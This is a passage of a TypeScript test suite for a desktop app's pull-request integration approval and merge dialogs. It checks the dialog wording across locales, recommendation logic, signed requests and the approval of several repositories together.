		const items: VerifyItem[] = [
			{ kind: "change_kinds", outcome: "confirm", code: "change_kind_unplanned", details: { kinds: [], unplanned } },
		];
		const codes = ["change_kind_unplanned"];
		const { approveIntegration, dialog } = setup(
			{ locale: () => "ko" },
			{ integrationPreview: () => json(200, integrationPreview({ items, confirm: codes })) },
		);
		await approveIntegration({ sessionId: "demo-7" });
		expect(dialogOptions(dialog).detail?.split("\n\n")[0]?.split("\n").at(-1)).toBe(line);
	});

	it("lists db_schema the db_changes item asks about without asking again, and no more line when every path shows (#96)", async () => {
		const items: VerifyItem[] = [
			{ kind: "required_checks", outcome: "pass", details: { required: ["ci"], rulesetRead: true, checks: [] } },
			{ kind: "db_changes", outcome: "confirm", code: "db_change_unplanned", details: { files: [] } },
			{
				kind: "change_kinds",
				outcome: "pass",
				details: {
					kinds: [
						{ kind: "db_schema", files: ["db/migrations/0001_init.sql"], count: 1, planned: false },
						{ kind: "external_api", files: ["api/openapi.yaml"], count: 1, planned: true },
					],
					unplanned: [],
				},
			},
		];
		const codes = ["db_change_unplanned"];
		const { approveIntegration, dialog } = setup({}, { integrationPreview: () => json(200, integrationPreview({ items, confirm: codes })) });
		await approveIntegration({ sessionId: "demo-7" });
		expect(dialogOptions(dialog).detail?.split("\n\n")[0]?.split("\n")).toEqual([
			"Task: Fix the flaky login test",
			"Head: 1234567890ab",
			"Passed: 2 of 3 verification items",
			"Files to read yourself · Database schema (1)",
			"    db/migrations/0001_init.sql",
			"Files to read yourself · External API (1)",
			"    api/openapi.yaml",
			"Adds SQL files, but the plan's change kinds do not name db_schema.",
		]);
	});

	// The phone's summary (backend/internal/service/ladophone/summary_test.go)
	// words these lines with the same Korean characters.
	it("names the checks the rules do not require that failed or still run, in Korean (#120)", async () => {
		const items: VerifyItem[] = [
			{
				kind: "required_checks",
				outcome: "pass",
				details: {
					required: ["build-test", "ci-ok"],
					rulesetRead: true,
					// The record lists the checks by name.
					checks: [
						{ name: "build-test", status: "passed", required: true },
						{ name: "ci-ok", status: "passed", required: true },
						{ name: "docs", status: "passed", required: false },
						{ name: "e2e-nightly", status: "in_progress", required: false },
						{ name: "lint-extra", status: "skipped", required: false },
						{ name: "live-feeds", status: "failed", required: false },
						{ name: "npm audit", status: "cancelled", required: false },
						{ name: "perf", status: "queued", required: false },
						{ name: "scan", status: "unknown", required: false },
						{ name: "z-preview", status: "in_progress", required: false },
					],
				},
			},
			{ kind: "paths", outcome: "confirm", code: "outside_plan", details: { protected: [], outsidePlan: ["docs/a.md"], outsideCount: 1 } },
		];
		const codes = ["outside_plan"];
		const { approveIntegration, calls, dialog } = setup(
			{ locale: () => "ko" },
			{ integrationPreview: () => json(200, integrationPreview({ items, confirm: codes })) },
		);
		await approveIntegration({ sessionId: "demo-7" });
		expect(dialogOptions(dialog).detail?.split("\n\n")[0]?.split("\n")).toEqual([
			"작업: Fix the flaky login test",
			"head: 1234567890ab",
			"검증 항목 2개 중 1개 통과",
			"필수가 아닌 검사 실패 (2): live-feeds, npm audit. 이 검사는 병합을 막지 않습니다.",
			// Four still run, three are named.
			"필수가 아닌 검사 진행 중 (4): e2e-nightly, perf, scan, …. LADO는 이 검사를 기다리지 않고 병합합니다.",
			"계획 밖 변경 경로 (1): docs/a.md",
		]);
		expect(JSON.parse(String(calls[2]!.init.body)).acknowledge).toEqual(codes);
	});

	it.each([
		{
			name: "one that failed",
			checks: [
				{ name: "ci", status: "passed", required: true },
				{ name: "docs", status: "failed", required: false },
			],
			lines: ["Failed checks that are not required (1): docs. They do not block the merge."],
		},
		{
			name: "one still running",
			checks: [
				{ name: "ci", status: "passed", required: true },
				{ name: "e2e", status: "queued", required: false },
			],
			lines: ["Checks still running that are not required (1): e2e. LADO merges without waiting for them."],
		},
		{
			name: "none: those not required passed or were skipped",
			checks: [
				{ name: "ci", status: "passed", required: true },
				{ name: "docs", status: "passed", required: false },
				{ name: "e2e", status: "skipped", required: false },
			],
			lines: [],
		},
		{
			// Rules that name no check make every check required.
			name: "none: every check is required",
			checks: [
				{ name: "ci", status: "passed", required: true },
				{ name: "lint", status: "skipped", required: true },
			],
			lines: [],
		},
	])("adds a line for the checks not required only when it names one: $name (#120)", async ({ checks, lines }) => {
		const items: VerifyItem[] = [{ kind: "required_checks", outcome: "pass", details: { required: ["ci"], rulesetRead: true, checks } }];
		const { approveIntegration, dialog } = setup({}, { integrationPreview: () => json(200, integrationPreview({ outcome: "pass", items, confirm: [] })) });
		await approveIntegration({ sessionId: "demo-7" });
		expect(dialogOptions(dialog).detail?.split("\n\n")[0]?.split("\n")).toEqual([
			"Task: Fix the flaky login test",
			"Head: 1234567890ab",
			"Passed: 1 of 1 verification items",
			...lines,
		]);
	});

	it("does not ask while LADO still verifies the head or a check on it failed", async () => {
		const items: VerifyItem[] = [
			{ kind: "required_checks", outcome: "fail", code: "checks_failed", details: { checks: [] } },
			{ kind: "commands", outcome: "wait", code: "commands_running", details: { runs: [] } },
			{ kind: "review", outcome: "wait", code: "review_pending", details: {} },
		];
		const { approveIntegration, calls, dialog } = setup({}, { integrationPreview: () => json(200, integrationPreview({ outcome: "fail", items, confirm: [] })) });
		await expect(approveIntegration({ sessionId: "demo-7" })).resolves.toMatchObject({
			status: "error",
			code: "LADO_INTEGRATION_NOT_READY",
			details: { reasons: ["checks_failed", "commands_running", "review_pending"] },
		});
		expect(dialog.showMessageBox).not.toHaveBeenCalled();
		expect(calls.map(({ init }) => init.method)).toEqual(["GET", "POST"]);
	});

	it("does not ask about a run without an open pull request, a head LADO has not seen or one approved already", async () => {
		const cases: [Partial<ExecutionResponse>, string][] = [
			[{ pr: undefined }, "LADO_EXECUTION_NO_PR"],
			[{ pr: { closed: false, merged: true, number: 7, url: PR_URL, headSha: HEAD } }, "LADO_EXECUTION_NO_PR"],
			[{ pr: { closed: true, merged: false, number: 7, url: PR_URL, headSha: HEAD } }, "LADO_EXECUTION_NO_PR"],
			[{ pr: { closed: false, merged: false, number: 7, url: PR_URL } }, "LADO_INTEGRATION_NOT_READY"],
			[{ integration: integrationApproved.approval }, "LADO_INTEGRATION_ALREADY_APPROVED"],
		];
		for (const [overrides, code] of cases) {
			const { approveIntegration, calls, dialog } = setup({}, { execution: () => json(200, executionResponse(overrides)) });
			await expect(approveIntegration({ sessionId: "demo-7" }), code).resolves.toMatchObject({ status: "error", code });
			expect(dialog.showMessageBox).not.toHaveBeenCalled();
			expect(calls.map(({ init }) => init.method)).toEqual(["GET"]);
		}
	});

	it("sends nothing when the human cancels", async () => {
		const { approveIntegration, calls, dialog } = setup();
		dialog.showMessageBox.mockResolvedValueOnce({ response: 0, checkboxChecked: false });
		await expect(approveIntegration({ sessionId: "demo-7" })).resolves.toEqual({ status: "cancelled" });
		// Only the read and the dry run, which needs no proof.
		expect(calls.map(({ init }) => init.method)).toEqual(["GET", "POST"]);
		expectUnsigned(calls[1]!, "POST", previewBody);
	});

	it("refuses the merge choice while another confirmation is open", async () => {
		const { approve, approveIntegration, dialog } = setup();
		let answer: (value: { response: number; checkboxChecked: boolean }) => void = () => {};
		dialog.showMessageBox.mockImplementationOnce(
			() => new Promise<{ response: number; checkboxChecked: boolean }>((resolve) => { answer = resolve; }),
		);
		const plan = approve({ revisionId: "lado-plan-1" });
		await vi.waitFor(() => expect(dialog.showMessageBox).toHaveBeenCalledTimes(1));

		await expect(approveIntegration({ sessionId: "demo-7" })).resolves.toEqual({ status: "cancelled" });
		expect(dialog.showMessageBox).toHaveBeenCalledTimes(1);

		answer({ response: 0, checkboxChecked: false });
		await plan;
	});

	// #31: LADO's recommendation is selected when the window opens, and the
	// line beside the choices names the reason that decides.
	it("selects LADO's recommendation first and names its reason", async () => {
		const cases: [Recommendation, number, string][] = [
			[mergeNow, 2, "LADO recommends “Approve and merge now”: nothing holds the merge back."],
			[
				{ mode: "approve_only", fixed: false, reasons: [{ code: "earlier_overlap", issue: 26, prNumber: 27, paths: ["src/a.ts"] }] },
				1,
				"LADO recommends “Approve only, merge later”: #26 should merge first — an earlier task changing the same paths has not merged.",
			],
			[
				{ mode: "approve_only", fixed: false, reasons: [{ code: "approved_waiting", prNumber: 29 }, { code: "merge_deploys" }] },
				1,
				"LADO recommends “Approve only, merge later”: PR #29 is approved and waits to be merged — so this one does not go in before it.",
			],
			[
				{ mode: "approve_only", fixed: false, reasons: [{ code: "earlier_overlap" }] },
				1,
				"LADO recommends “Approve only, merge later”: another task should merge first — an earlier task changing the same paths has not merged.",
			],
			[
				{ mode: "approve_only", fixed: false, reasons: [{ code: "merge_deploys" }] },
				1,
				"LADO recommends “Approve only, merge later”: a merge into this project's base branch deploys it.",
			],
			[
				{ mode: "approve_only", fixed: false, reasons: [{ code: "unknown" }] },
				1,
				"LADO recommends “Approve only, merge later”: LADO could not work out a recommendation.",
			],
		];
		for (const [recommendation, defaultId, line] of cases) {
			const { approveIntegration, dialog } = setup({}, { integrationPreview: () => json(200, integrationPreview({ recommendation })) });
			await approveIntegration({ sessionId: "demo-7" });
			const options = dialogOptions(dialog);
			expect(options.buttons, line).toEqual(["Cancel", "Approve only, merge later", "Approve and merge now"]);
			expect(options.defaultId, line).toBe(defaultId);
			expect(options.cancelId, line).toBe(0);
			expect(options.detail?.split("\n").at(-1), line).toBe(line);
		}
	});

	it("signs the choice the human makes, also against the recommendation", async () => {
		const overlap: Recommendation = { mode: "approve_only", fixed: false, reasons: [{ code: "earlier_overlap", issue: 26 }] };
		for (const [response, mergeMode] of [
			[1, "approve_only"],
			[2, "merge_now"],
		] as const) {
			const { approveIntegration, calls, dialog } = setup({}, { integrationPreview: () => json(200, integrationPreview({ recommendation: overlap })) });
			dialog.showMessageBox.mockResolvedValueOnce({ response, checkboxChecked: false });
			await expect(approveIntegration({ sessionId: "demo-7" }), mergeMode).resolves.toMatchObject({ status: "approved" });
			expectSigned(
				calls[2]!,
				"POST",
				JSON.stringify({ prUrl: PR_URL, headSha: HEAD, verificationSha256: VERIFY_SHA, acknowledge: confirmCodes, mergeMode }),
			);
		}
	});

	it("does not ask when the dry run has no recommendation it can read", async () => {
		for (const recommendation of [undefined, { mode: "later", fixed: false, reasons: [] }, { mode: "merge_now", reasons: [] }]) {
			const { approveIntegration, calls, dialog } = setup(
				{},
				{ integrationPreview: () => json(200, { ...integrationPreview(), recommendation }) },
			);
			await expect(approveIntegration({ sessionId: "demo-7" }), JSON.stringify(recommendation)).resolves.toMatchObject({
				status: "error",
				code: UNREADABLE,
			});
			expect(dialog.showMessageBox).not.toHaveBeenCalled();
			expect(calls.map(({ init }) => init.method)).toEqual(["GET", "POST"]);
		}
	});

	it("refuses an untrusted sender and an invalid session id", async () => {
		for (const [input, sender, code] of [
			[{ sessionId: "demo-7" }, { id: 99 }, "LADO_PRESENCE_UNTRUSTED_SENDER"],
			[{ sessionId: "../demo" }, undefined, "LADO_SESSION_ID_INVALID"],
			[{ sessionId: "" }, undefined, "LADO_SESSION_ID_INVALID"],
			[null, undefined, "LADO_SESSION_ID_INVALID"],
		] as const) {
			const { approveIntegration, dialog, fetch } = setup();
			await expect(approveIntegration(input, sender ?? undefined), code).resolves.toMatchObject({ status: "error", code });
			expect(fetch).not.toHaveBeenCalled();
			expect(dialog.showMessageBox).not.toHaveBeenCalled();
		}
	});

	it("does not ask about a dry run of another head and returns the daemon's refusals", async () => {
		const other = setup({}, { integrationPreview: () => json(200, integrationPreview({ headSha: "e".repeat(40) })) });
		await expect(other.approveIntegration({ sessionId: "demo-7" })).resolves.toMatchObject({ status: "error", code: UNREADABLE });
		expect(other.dialog.showMessageBox).not.toHaveBeenCalled();

		const moved = {
			error: "conflict",
			code: "LADO_INTEGRATION_HEAD_CHANGED",
			message: "The pull request has a new head.",
			details: { headSha: HEAD, currentHeadSha: "e".repeat(40) },
		};
		const refusedPreview = setup({}, { integrationPreview: () => json(409, moved) });
		await expect(refusedPreview.approveIntegration({ sessionId: "demo-7" })).resolves.toEqual({
			status: "error",
			code: moved.code,
			message: moved.message,
			details: moved.details,
		});
		expect(refusedPreview.dialog.showMessageBox).not.toHaveBeenCalled();

		const changed = { error: "conflict", code: "LADO_VERIFICATION_CHANGED", message: "The verification changed." };
		const refused = setup({}, { integration: () => json(409, changed) });
		await expect(refused.approveIntegration({ sessionId: "demo-7" })).resolves.toEqual({
			status: "error",
			code: changed.code,
			message: changed.message,
		});
	});

	// Review fixes of #15: rules LADO could not read may protect the branch
	// (U4), a check from one app only cannot be LADO's (Q3), and a deleted
	// local base branch is named (V7).
	it("words protection and the base branch as they stand", async () => {
		const withItem = (item: VerifyItem) => confirmItems.map((other) => (other.kind === item.kind ? item : other));
		const detailOf = async (items: VerifyItem[], confirm: string[]) => {
			const { approveIntegration, dialog } = setup({}, { integrationPreview: () => json(200, integrationPreview({ items, confirm })) });
			await approveIntegration({ sessionId: "demo-7" });
			return dialogOptions(dialog).detail ?? "";
		};
		const unknown = await detailOf(
			withItem({
				kind: "protection",
				outcome: "confirm",
				code: "protection_unknown",
				details: { provider: "github", repo: "acme/demo", branch: "main", missing: [], errorClass: "http_502", error: "the host answered 502" },
			}),
			["commit_messages_unclear", "outside_plan", "protection_unknown"],
		);
		expect(unknown).toContain("LADO could not read the base branch's rules: the host answered 502");
		expect(unknown).not.toContain("This repository is not protected");

		const appBound = await detailOf(
			withItem({
				kind: "protection",
				outcome: "confirm",
				code: "unprotected",
				details: { provider: "github", repo: "acme/demo", branch: "main", missing: ["required_status_checks:lado/integration:any_source"] },
			}),
			confirmCodes,
		);
		expect(appBound).toContain("The base branch's rules lack (1): lado/integration from any source");
		expect(appBound).toContain("set the check's source to “Any source”");
		expect(appBound).toContain("This repository is not protected");

		const deleted = await detailOf(
			withItem({
				kind: "base_branch",
				outcome: "confirm",
				code: "base_deleted",
				details: { branch: "main", remote: "origin", moved: [], alreadyOnBase: false, dispatchCommit: "c".repeat(40), deleted: true },
			}),
			["base_deleted", ...confirmCodes],
		);
		expect(deleted).toContain("The local main was at ccccccc when the run started and is gone now.");

		const advanced = await detailOf(
			withItem({
				kind: "base_branch",
				outcome: "confirm",
				code: "base_advanced",
				details: { branch: "main", remote: "origin", moved: [], alreadyOnBase: false, advanced: true, advancedTip: "e".repeat(40) },
			}),
			["base_advanced", ...confirmCodes],
		);
		expect(advanced).toContain("The remote main moved to eeeeeee after this head branched off; no files overlap.");

		// The PR is in another repository than its issue (#59): the line has
		// its own words, not the fallback that names an unknown code.
		const notDefault = await detailOf(
			withItem({
				kind: "base_branch",
				outcome: "confirm",
				code: "base_not_default",
				details: { branch: "develop", remote: "origin", moved: [], alreadyOnBase: false, defaultBranch: "main", dispatchBranch: "master" },
			}),
			["base_not_default", ...confirmCodes],
		);
		expect(notDefault).toContain(
			"The PR targets develop and the run started from master, but the default branch of the PR's repository is main.",
		);
		expect(notDefault).not.toContain("Also to confirm");
	});

	it("names a GitLab branch's missing parts and says LADO posts its status there too (#21)", async () => {
		const withItem = (item: VerifyItem) => confirmItems.map((other) => (other.kind === item.kind ? item : other));
		const missing = ["protected_branch", "pipeline_must_succeed", "skipped_pipeline", "integration_status"];
		const { approveIntegration, dialog } = setup(
			{},
			{
				integrationPreview: () =>
					json(
						200,
						integrationPreview({
							items: withItem({
								kind: "protection",
								outcome: "confirm",
								code: "unprotected",
								details: { provider: "gitlab", repo: "group/app", branch: "main", missing },
							}),
							confirm: confirmCodes,
						}),
					),
			},
		);
		await approveIntegration({ sessionId: "demo-7" });
		const detail = dialogOptions(dialog).detail ?? "";
		expect(detail).toContain(
			"The base branch's rules lack (4): Protected branch, Pipelines must succeed, Skipped pipelines not counted as successful, …",
		);
		expect(detail).toContain("On approval, LADO posts the lado/integration status on this head");
		expect(detail).toContain("This repository is not protected");

		// The other two parts read in the app's words too, in every language.
		for (const locale of ["en", "ko", "ja", "zh-CN", "es", "fr", "de", "pt-BR"] as const) {
			const one = setup(
				{ locale: () => locale },
				{
					integrationPreview: () =>
						json(
							200,
							integrationPreview({
								items: withItem({
									kind: "protection",
									outcome: "confirm",
									code: "unprotected",
									details: { provider: "gitlab", repo: "group/app", branch: "main", missing: ["push_access", "force_push"] },
								}),
								confirm: confirmCodes,
							}),
						),
				},
			);
			await one.approveIntegration({ sessionId: "demo-7" });
			const words = dialogOptions(one.dialog).detail ?? "";
			expect(words, locale).toContain(trayCatalogs[locale]["lado.protection.part.pushAccess"]);
			expect(words, locale).toContain(trayCatalogs[locale]["lado.protection.part.forcePush"]);
			expect(words, locale).not.toContain("push_access");
		}
	});

	it("keeps a record from before #21, whose GitLab protection is unprotected_gitlab, without the status line", async () => {
		const withItem = (item: VerifyItem) => confirmItems.map((other) => (other.kind === item.kind ? item : other));
		const { approveIntegration, dialog } = setup(
			{},
			{
				integrationPreview: () =>
					json(
						200,
						integrationPreview({
							items: withItem({ kind: "protection", outcome: "confirm", code: "unprotected_gitlab", details: { provider: "gitlab", branch: "main" } }),
							confirm: ["unprotected_gitlab", ...confirmCodes.filter((code) => code !== "unprotected")],
						}),
					),
			},
		);
		await approveIntegration({ sessionId: "demo-7" });
		const detail = dialogOptions(dialog).detail ?? "";
		expect(detail).toContain("LADO does not read GitLab's branch protection.");
		expect(detail).not.toContain("LADO posts the lado/integration status");
		expect(detail).toContain("This repository is not protected");
	});

	it("words the confirmation from main's catalog in the current language", async () => {
		const { approveIntegration, dialog } = setup({ locale: () => "ko" });
		await approveIntegration({ sessionId: "demo-7" });
		const ko = trayCatalogs.ko;
		const options = dialogOptions(dialog);
		expect(options.message).toBe(ko["lado.presence.integration.title"].replace("{{number}}", "7").replace("{{branch}}", "main"));
		expect(options.buttons).toEqual([
			ko["lado.presence.cancel"],
			ko["lado.presence.integration.approveOnly"],
			ko["lado.presence.integration.approveAndMerge"],
		]);
		expect(options.detail?.split("\n").at(-1)).toBe("LADO 추천: «승인하고 바로 병합» — 막을 이유가 없습니다");
		expect(options.detail?.split("\n")[0]).toBe(ko["lado.presence.integration.task"].replace("{{task}}", "Fix the flaky login test"));
		expect(options.detail).toContain(ko["lado.presence.integration.nextUnprotected"]);
	});
});

// A workspace task with a pull request in each of several repositories
// approves them together (#64).
describe("approving a task's pull requests together", () => {
	type TrackedPR = components["schemas"]["LadoExecutionTrackedPRResponse"];
	type PRAnswer = components["schemas"]["LadoIntegrationApprovePRResponse"];
	const executionPath = "/api/v1/lado/executions/demo-7";
	const approvePath = `${executionPath}/integration-approve`;
	const BACK_URL = "https://github.com/acme/back/pull/3";
	const FRONT_URL = "https://github.com/acme/front/pull/5";
	const BACK_HEAD = "b".repeat(40);
	const FRONT_HEAD = "c".repeat(40);
	const BACK_SHA = "1".repeat(64);
	const FRONT_SHA = "2".repeat(64);

	function tracked(overrides: Partial<TrackedPR> & Pick<TrackedPR, "url" | "repo" | "position" | "number">): TrackedPR {
		return {
			closed: false,
			merged: false,
			settled: false,
			state: "integration_pending",
			targetBranch: "main",
			integration: { headApproved: false },
			...overrides,
		};
	}
	const back = tracked({ url: BACK_URL, repo: "back", position: 0, number: 3, headSha: BACK_HEAD });
	const front = tracked({ url: FRONT_URL, repo: "front", position: 1, number: 5, headSha: FRONT_HEAD });
	// The daemon lists them in merge order; main does not rely on it.
	const execution = (prs: TrackedPR[] = [front, back]) =>
		executionResponse({
			pr: { closed: false, headSha: BACK_HEAD, merged: false, number: 3, targetBranch: "main", url: BACK_URL },
			trackedPrs: prs,
			prRepos: ["back", "front"],
		});

	function answer(prUrl: string, headSha: string, sum: string, overrides: Partial<PRAnswer> = {}): PRAnswer {
		const preview = integrationPreview({ headSha });
		return {
			prUrl,
			confirm: confirmCodes,
			verification: { ...preview.verification, prUrl, sha256: sum },
			verificationSha256: sum,
			...overrides,
		};
	}
	const approval = (headSha: string, sum: string) => ({ ...integrationApproved.approval!, headSha, verificationSha256: sum });
	const answers = (prs: PRAnswer[], recommendation: Recommendation = mergeNow) => json(200, { ...integrationPreview({ recommendation }), prs });

	it("sends one dry run, lists every open PR in one confirmation, then signs one request naming each head", async () => {
		const approved = {
			...integrationApproved,
			prs: [
				answer(BACK_URL, BACK_HEAD, BACK_SHA, { approval: approval(BACK_HEAD, BACK_SHA) }),
				answer(FRONT_URL, FRONT_HEAD, FRONT_SHA, { approval: approval(FRONT_HEAD, FRONT_SHA) }),
			],
		};
		const { approveIntegration, calls, dialog } = setup(
			{},
			{
				execution: () => json(200, execution()),
				integrationPreview: () => answers([answer(FRONT_URL, FRONT_HEAD, FRONT_SHA), answer(BACK_URL, BACK_HEAD, BACK_SHA)]),
				integration: () => json(200, approved),
			},
		);

		await expect(approveIntegration({ sessionId: "demo-7" })).resolves.toEqual({ status: "approved", integration: approved });
		expect(calls.map(({ url, init }) => [init.method, url])).toEqual([
			["GET", `${BASE}${executionPath}`],
			["POST", `${BASE}${approvePath}`],
			["POST", `${BASE}${approvePath}`],
		]);
		expectUnsigned(
			calls[1]!,
			"POST",
			JSON.stringify({ prs: [{ prUrl: BACK_URL, headSha: BACK_HEAD }, { prUrl: FRONT_URL, headSha: FRONT_HEAD }], dryRun: true }),
		);
		expect(dialogOptions(dialog).message).toBe("Approve the integration of this task's 2 pull requests?");
		const blocks = dialogOptions(dialog).detail?.split("\n\n") ?? [];
		expect(blocks[0]).toBe("Task: Fix the flaky login test");
		expect(blocks[1]?.split("\n").slice(0, 3)).toEqual(["PR #3 in back into main", "Head: bbbbbbbbbbbb", "Passed: 3 of 6 verification items"]);
		expect(blocks[2]?.split("\n").slice(0, 2)).toEqual(["PR #5 in front into main", "Head: cccccccccccc"]);
		expect(blocks[3]).toBe(
			"On approval, LADO posts the lado/integration status on each head. " +
				"With “Approve and merge now”, LADO checks each pull request again and merges them through AO's merge route in the order listed; " +
				"with “Approve only”, merge them later, in that order, with the Merge button in the app. " +
				"Some of these repositories are not protected: LADO only detects a merge without approval there.",
		);
		expect(blocks[4]).toBe("LADO recommends “Approve and merge now”: nothing holds the merge back.");
		expect(dialogOptions(dialog).buttons).toEqual(["Cancel", "Approve only, merge later", "Approve and merge now"]);
		expect(dialogOptions(dialog).defaultId).toBe(2);
		// One proof over the bytes that name both heads, in merge order, and the choice.
		expectSigned(
			calls[2]!,
			"POST",
			JSON.stringify({
				prs: [
					{ prUrl: BACK_URL, headSha: BACK_HEAD, verificationSha256: BACK_SHA, acknowledge: confirmCodes },
					{ prUrl: FRONT_URL, headSha: FRONT_HEAD, verificationSha256: FRONT_SHA, acknowledge: confirmCodes },
				],
				mergeMode: "approve_only",
			}),
		);
	});

	it("says LADO applies the pre-merge SQL and merges them in order when a head has it (#97)", async () => {
		const dbItem: VerifyItem = {
			kind: "db_changes",
			outcome: "pass",
			details: { repo: "back", files: [{ path: "db/001.sql", blobSha: BLOB_A, phase: "pre_merge" }], modified: [], planned: true },
		};
		const backAnswer = answer(BACK_URL, BACK_HEAD, BACK_SHA);
		backAnswer.verification.items = [...confirmItems, dbItem];
		const { approveIntegration, calls, dialog } = setup(
			{},
			{
				execution: () => json(200, execution()),
				integrationPreview: () => answers([answer(FRONT_URL, FRONT_HEAD, FRONT_SHA), backAnswer], dbChangeOnly),
				integration: () =>
					json(200, {
						...integrationApproved,
						prs: [
							answer(BACK_URL, BACK_HEAD, BACK_SHA, { approval: approval(BACK_HEAD, BACK_SHA) }),
							answer(FRONT_URL, FRONT_HEAD, FRONT_SHA, { approval: approval(FRONT_HEAD, FRONT_SHA) }),
						],
					}),
			},
		);
		await expect(approveIntegration({ sessionId: "demo-7" })).resolves.toMatchObject({ status: "approved" });
		const en = trayCatalogs.en;
		const blocks = dialogOptions(dialog).detail?.split("\n\n") ?? [];
		expect(blocks[1]).toContain("SQL before merge: db/001.sql\n    -- a1a1\n    ALTER TABLE users\n    ADD COLUMN age int;");
		expect(blocks[3]).toBe(`${en["lado.presence.integration.nextDbChangesMany"]} ${en["lado.presence.integration.nextUnprotectedMany"]}`);
		expect(blocks[4]).toBe(
			"Only “Approve and merge now” is possible: the head has production database SQL, which LADO applies before it merges right away.",
		);
		// Merging right after the SQL is the only choice (ADR 0013).
		expect(dialogOptions(dialog).buttons).toEqual(["Cancel", "Approve and merge now"]);
		expect(dialogOptions(dialog).defaultId).toBe(1);
		expect(JSON.parse(String(calls[3]!.init.body)).mergeMode).toBe("merge_now");
		// The excerpt is read by the blob the approval signs.
		const file = new URL(calls[2]!.url);
		expect([calls[2]!.init.method, file.pathname, file.searchParams.get("prUrl"), file.searchParams.get("blobSha")]).toEqual([
			"GET",
			`${executionPath}/db-changes/file`,
			BACK_URL,
			BLOB_A,
		]);
		expect(calls.map(({ init }) => init.method)).toEqual(["GET", "POST", "GET", "POST"]);
	});

	it("does not ask while one PR's head waits or fails", async () => {
		const waiting: VerifyItem[] = [
			{ kind: "required_checks", outcome: "wait", code: "checks_pending", details: { required: ["ci"], rulesetRead: true, checks: [] } },
		];
		const { approveIntegration, calls, dialog } = setup(
			{},
			{
				execution: () => json(200, execution()),
				integrationPreview: () =>
					answers([
						answer(BACK_URL, BACK_HEAD, BACK_SHA),
						answer(FRONT_URL, FRONT_HEAD, FRONT_SHA, {
							confirm: [],
							verification: { ...answer(FRONT_URL, FRONT_HEAD, FRONT_SHA).verification, items: waiting, outcome: "wait" },
						}),
					]),
			},
		);
		await expect(approveIntegration({ sessionId: "demo-7" })).resolves.toMatchObject({
			status: "error",
			code: "LADO_INTEGRATION_NOT_READY",
			details: { reasons: ["checks_pending"] },
		});
		expect(dialog.showMessageBox).not.toHaveBeenCalled();
		expect(calls).toHaveLength(2);
	});

	it("names a head approved already and still sends it, and refuses when every head is", async () => {
		const approvedBack = { ...back, integration: { headApproved: true, statusState: "posted" as const } };
		const { approveIntegration, calls, dialog } = setup(
			{},
			{
				execution: () => json(200, execution([approvedBack, front])),
				integrationPreview: () => answers([answer(BACK_URL, BACK_HEAD, BACK_SHA), answer(FRONT_URL, FRONT_HEAD, FRONT_SHA)]),
				integration: () =>
					json(200, {
						...integrationApproved,
						prs: [
							answer(BACK_URL, BACK_HEAD, BACK_SHA, { approval: approval(BACK_HEAD, BACK_SHA) }),
							answer(FRONT_URL, FRONT_HEAD, FRONT_SHA, { approval: approval(FRONT_HEAD, FRONT_SHA) }),
						],
					}),
			},
		);
		await expect(approveIntegration({ sessionId: "demo-7" })).resolves.toMatchObject({ status: "approved" });
		expect(dialogOptions(dialog).detail?.split("\n\n")[1]).toContain("This head is approved already; LADO leaves its approval as it is.");
		expect(JSON.parse(String(calls[2]!.init.body)).prs.map((pr: { prUrl: string }) => pr.prUrl)).toEqual([BACK_URL, FRONT_URL]);

		const both = setup(
			{},
			{ execution: () => json(200, execution([approvedBack, { ...front, integration: { headApproved: true } }])) },
		);
		await expect(both.approveIntegration({ sessionId: "demo-7" })).resolves.toMatchObject({
			status: "error",
			code: "LADO_INTEGRATION_ALREADY_APPROVED",
		});
		expect(both.calls).toHaveLength(1);
	});

	it("approves the open PR alone, as a run with one PR, once the other merged", async () => {
		const { approveIntegration, calls, dialog } = setup(
			{},
			{
				execution: () => json(200, execution([{ ...back, merged: true, state: "completed" }, front])),
				integrationPreview: () => json(200, { ...integrationPreview({ headSha: FRONT_HEAD }), verification: answer(FRONT_URL, FRONT_HEAD, VERIFY_SHA).verification }),
			},
		);
		await approveIntegration({ sessionId: "demo-7" });
		expectUnsigned(calls[1]!, "POST", JSON.stringify({ prUrl: FRONT_URL, headSha: FRONT_HEAD, dryRun: true }));
		expect(dialogOptions(dialog).message).toBe("Approve the integration of PR #5 into main?");
		expectSigned(
			calls[2]!,
			"POST",
			JSON.stringify({ prUrl: FRONT_URL, headSha: FRONT_HEAD, verificationSha256: VERIFY_SHA, acknowledge: confirmCodes, mergeMode: "approve_only" }),
		);
	});

	it("refuses a dry run that leaves a PR out or names another", async () => {
		for (const prs of [[answer(BACK_URL, BACK_HEAD, BACK_SHA)], [answer(BACK_URL, BACK_HEAD, BACK_SHA), answer(BACK_URL, BACK_HEAD, BACK_SHA)]]) {
			const { approveIntegration, dialog } = setup({}, { execution: () => json(200, execution()), integrationPreview: () => answers(prs) });
			await expect(approveIntegration({ sessionId: "demo-7" })).resolves.toMatchObject({ status: "error", code: "LADO_PRESENCE_ANSWER_UNREADABLE" });
			expect(dialog.showMessageBox).not.toHaveBeenCalled();
		}
	});
});

// #31: the Merge button of a head approved only, or one whose merge LADO
// stopped, asks LADO to merge it through AO's merge route.
describe("merging an approved head with the Merge button", () => {
	const executionPath = "/api/v1/lado/executions/demo-7";
	const mergePath = `${executionPath}/integration-merge`;
	const approvedOnly = (merge: Partial<LadoPresenceMerge> = {}) =>
		executionResponse({ state: "integrating", integration: { ...integrationApproved.approval!, merge: mergeAnswer(merge) } });

	it("reads the run itself, sends LADO's check as a dry run, confirms, then signs the merge of the approved head", async () => {
		const { mergeIntegration, calls, dialog, window } = setup({}, { execution: () => json(200, approvedOnly()) });
		// The renderer cannot name the head.
		const result = await mergeIntegration({ sessionId: "demo-7", prUrl: PR_URL, headSha: "0".repeat(40) });

		expect(result).toEqual({ status: "queued", merge: mergeAnswer({ state: "queued", requestedBy: "human:dev-presence" }) });
		expect(dialog.showMessageBox).toHaveBeenCalledWith(
			window,
			expect.objectContaining({ type: "question", message: "Merge PR #7 into main?", buttons: ["Cancel", "Merge"], defaultId: 0, cancelId: 0 }),
		);
		expect(dialogOptions(dialog).detail).toBe(
			[
				"Task: Fix the flaky login test",
				"Head: 1234567890ab",
				"Approved, waiting to be merged",
				"",
				"LADO checks the head on the host, AO's merge gate and what blocks the merge again, then merges through AO's merge route. If a check fails, it does not merge.",
			].join("\n"),
		);
		expect(calls.map(({ url, init }) => [init.method, url])).toEqual([
			["GET", `${BASE}${executionPath}`],
			["POST", `${BASE}${mergePath}`],
			["POST", `${BASE}${mergePath}`],
		]);
